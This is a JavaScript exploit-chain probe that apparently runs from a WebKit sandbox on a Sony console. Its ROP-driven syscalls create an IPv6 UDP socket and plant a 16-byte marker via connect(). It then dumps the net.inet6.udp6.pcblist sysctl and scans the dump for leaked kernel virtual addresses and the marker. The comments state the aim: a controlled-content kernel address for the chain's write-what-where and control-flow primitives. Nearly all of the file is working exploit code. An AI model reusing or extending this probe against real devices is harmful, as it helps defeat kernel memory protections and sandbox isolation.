// LINCHPIN probe (convergence hunt, Candidate A): does net.inet6.udp6.pcblist sysctl disclose
// inpcb kernel VAs from the WebKit sandbox? If yes, inp_faddr (set by connect() to a 16-byte
// marker we control) sits at inpVA+offset => a CONTROLLED-CONTENT kernel VA = the audit's
// central blocker, aimable by F7 write-what-where / F6-beta control-flow.
//
// In-ROP call-list (proven model) + errno carrier (true errno of the pcblist sysctl):
//   1. socket(AF_INET6,DGRAM)            -> fd (socket:true forwards to connect)
//   2. connect(fd,&sin6{addr=MARKER})    -> lands MARKER in inp_faddr
//   3. sysctl([0,3],2, oidbuf,&oidlen, "net.inet6.udp6.pcblist", len)  -> numeric MIB into oidbuf
//   4. sysctl(oidbuf, 4, databuf,&datalen, 0,0)  -> pcblist dump (THE question)
//   5. errno_fn + UDP carrier            -> snapshot pcblist errno
// poc_main: reports ret/errno/oidlen, then scans databuf for 0xffffffff8-range ptrs AND the
// 16-byte MARKER (proves inp_faddr is exported and locates the inpcb-VA->faddr offset).
// Non-destructive (read-only sysctl + one throwaway udp6 socket). Lint: ./lint.sh dce_pcblist.js

const SYS_SOCKET = 0x61;
const SYS_CONNECT = 0x62;
const SYS_BIND = 0x68;
const SYS_SENDTO = 0x85;
const SYS_RECVFROM = 0x1d;
const SYS_SYSCTL = 0xca;
// AF_INET(2), AF_INET6(28), SOCK_DGRAM(2) are core.js globals — do not redeclare.
const PORT = 0x3039;
const DATACAP = 0x4000;
const OIDCAP = 0x60;
const PCBLIST_NAME = 'net.inet6.udp6.pcblist';
// 16-byte recognizable inp_faddr marker (not a valid routable addr; connect still sets it)
const MARK = [0x41, 0x42, 0x43, 0x44, 0x45, 0x46, 0x47, 0x48, 0x49, 0x4a, 0x4b, 0x4c, 0x4d, 0x4e, 0x4f, 0x50];

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}
function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '2': 'ENOENT', '13': 'EACCES', '14': 'EFAULT', '22': 'EINVAL', '38': 'ENOTSUP', '42': 'ENOPROTOOPT' };
  return m['' + n] || `errno=${n}`;
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  // sockaddr_in6 with controlled sin6_addr marker
  const sin6 = malloc(28);
  for (let i = 0; i < 28; i++) write8(sin6 + i, 0);
  write8(sin6 + 0, 28);        // sin6_len
  write8(sin6 + 1, AF_INET6);  // sin6_family
  write8(sin6 + 2, 0x47); write8(sin6 + 3, 0x47); // sin6_port BE
  for (let i = 0; i < 16; i++) write8(sin6 + 8 + i, MARK[i]); // sin6_addr

  // name2oid: translate MIB [0,3]
  const mib03 = malloc(8);
  write32(mib03 + 0, 0); write32(mib03 + 4, 3);
  const nameStr = malloc(PCBLIST_NAME.length + 1);
  for (let i = 0; i < PCBLIST_NAME.length; i++) write8(nameStr + i, PCBLIST_NAME.charCodeAt(i));
  write8(nameStr + PCBLIST_NAME.length, 0);
  const oidbuf = malloc(OIDCAP);
  for (let i = 0; i < OIDCAP; i += 8) write64(oidbuf + i, 0n);
  const oidlen = malloc(8);
  write64(oidlen, BigInt(OIDCAP));

  // pcblist output
  const databuf = malloc(DATACAP);
  for (let i = 0; i < DATACAP; i += 8) write64(databuf + i, 0n);
  const datalen = malloc(8);
  write64(datalen, BigInt(DATACAP));

  // errno carrier
  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const scratch = malloc(8);
  write32(scratch, 0x5a5a5a5a);

  const sock = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]); sock.socket = true;
  const conn = poc_syscall(SYS_CONNECT, [0, sin6, 28]); conn.fd = true;
  const n2o = poc_syscall(SYS_SYSCTL, [mib03, 2, oidbuf, oidlen, nameStr, PCBLIST_NAME.length]);
  const pcb = poc_syscall(SYS_SYSCTL, [oidbuf, 4, databuf, datalen, 0, 0]);
  const errcall = { address: native_context.targets.errno_fn, args: [] };

  // carrier uses its own AF_INET socket (second socket:true would double-forward; keep separate
  // by NOT tagging carrier calls fd:true — forward the carrier fd explicitly)
  const csock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  const cbind = poc_syscall(SYS_BIND, [0, sa, 16]);
  const csend = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]);
  const crecv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]);
  csock.forward = [{ to: cbind, arg: 0 }, { to: csend, arg: 0 }, { to: crecv, arg: 0 }];
  errcall.forward = [{ to: csend, arg: 1 }];

  // slots: 0 getpid,1 sock,2 conn,3 n2o,4 pcb,5 errno_ptr,6 csock,7 cbind,8 csend,9 crecv
  st = { sock: 1, conn: 2, n2o: 3, pcb: 4, errptr: 5, csock: 6, cbind: 7, csend: 8, crecv: 9,
    oidbuf_off: oidbuf - backing, oidlen_off: oidlen - backing,
    databuf_off: databuf - backing, datalen_off: datalen - backing, scratch_off: scratch - backing };
  return [sock, conn, n2o, pcb, errcall, csock, cbind, csend, crecv];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('PCB', 'state missing'); flush_beacons(); return; }
  const fd = res32(st.sock), cr = res32(st.conn), n2o = res32(st.n2o), pcb = res32(st.pcb);
  const oidlen = Number(stage_view.getBigUint64(st.oidlen_off, true) & 0xffffffffn);
  const datalen = Number(stage_view.getBigUint64(st.datalen_off, true) & 0xffffffffn);
  const csock = res32(st.csock), cbind = res32(st.cbind), crecv = res32(st.crecv);
  const carrier_ok = csock >= 0 && cbind === 0 && crecv === 4;
  const errno_val = stage_view.getUint32(st.scratch_off, true) >>> 0;

  // numeric MIB resolved
  let mib = [];
  for (let i = 0; i < oidlen && i < OIDCAP; i += 4) mib.push(stage_view.getUint32(st.oidbuf_off + i, true) >>> 0);

  beacon('PCB', `sock=${fd} connect=${cr} name2oid=${n2o} oid_bytes=${oidlen} mib=[${mib.join(',')}] pcblist_ret=${pcb} data_bytes=${datalen} errno=${carrier_ok ? errno_val + '(' + errname(errno_val) + ')' : 'CARRIER-FAIL'}`);
  flush_beacons();

  if (pcb !== 0 || datalen <= 0) {
    beacon('PCB', `VERDICT pcblist blocked/empty (ret=${pcb}, errno=${carrier_ok ? errname(errno_val) : '?'}). ${errno_val === 1 || errno_val === 13 ? 'MAC/priv gate — Candidate A dead on 14.00, linchpin stays open.' : errno_val === 2 ? 'ENOENT — MIB wrong or sysctl name blocked; retry with mib from oid_bytes.' : 'inspect errno.'}`);
    flush_beacons();
    return;
  }

  // scan dump for kernel-range pointers and the controlled marker
  let ptrs = 0, firstPtr = null, markOff = -1;
  const scanLen = Math.min(datalen, DATACAP);
  for (let i = 0; i + 8 <= scanLen; i += 4) {
    const v = stage_view.getBigUint64(st.databuf_off + i, true);
    if ((v >> 40n) === 0xffffffn && v !== 0xffffffffffffffffn) { // 0xffffff8..../9.... kernel VA
      ptrs++;
      if (firstPtr === null) firstPtr = { off: i, val: v };
    }
  }
  // find MARKER (first 8 bytes) to locate inp_faddr within the exported struct
  const m0 = (BigInt(MARK[7]) << 56n) | (BigInt(MARK[6]) << 48n) | (BigInt(MARK[5]) << 40n) | (BigInt(MARK[4]) << 32n) |
             (BigInt(MARK[3]) << 24n) | (BigInt(MARK[2]) << 16n) | (BigInt(MARK[1]) << 8n) | BigInt(MARK[0]);
  for (let i = 0; i + 8 <= scanLen; i += 1) {
    if (stage_view.getBigUint64(st.databuf_off + i, true) === m0) { markOff = i; break; }
  }

  beacon('PCB', `dump: kernel_ptrs=${ptrs} firstPtr=${firstPtr ? '@+0x' + firstPtr.off.toString(16) + '=0x' + firstPtr.val.toString(16) : 'none'} marker@=${markOff >= 0 ? '0x' + markOff.toString(16) : 'NOT-FOUND'}`);
  flush_beacons();

  let verdict;
  if (ptrs > 0 && markOff >= 0) verdict = `LINCHPIN CANDIDATE HIT — pcblist exports ${ptrs} kernel VAs AND our controlled inp_faddr marker. inpcb VA + (markOff - struct_base) = controlled-content kernel VA. Map the xinpcb layout to get the inpVA->faddr delta, then aim F7/F6-beta here. Dump first 256B next.`;
  else if (ptrs > 0) verdict = `partial — ${ptrs} kernel VAs exported but marker not located (connect may not have set faddr, or addr scrubbed). Still a pointer leak; inspect struct layout.`;
  else if (markOff >= 0) verdict = `marker present but NO kernel VAs exported — Sony zeroed xso_so/xso_pcb (pointer-as-id sanitized). Candidate A yields controlled content but no VA; linchpin stays open via this route.`;
  else verdict = `data returned (${datalen}B) but neither kernel ptr nor marker found — wrong struct/MIB; dump raw bytes to inspect.`;
  beacon('PCB', `VERDICT ${verdict}`);
  flush_beacons();
}
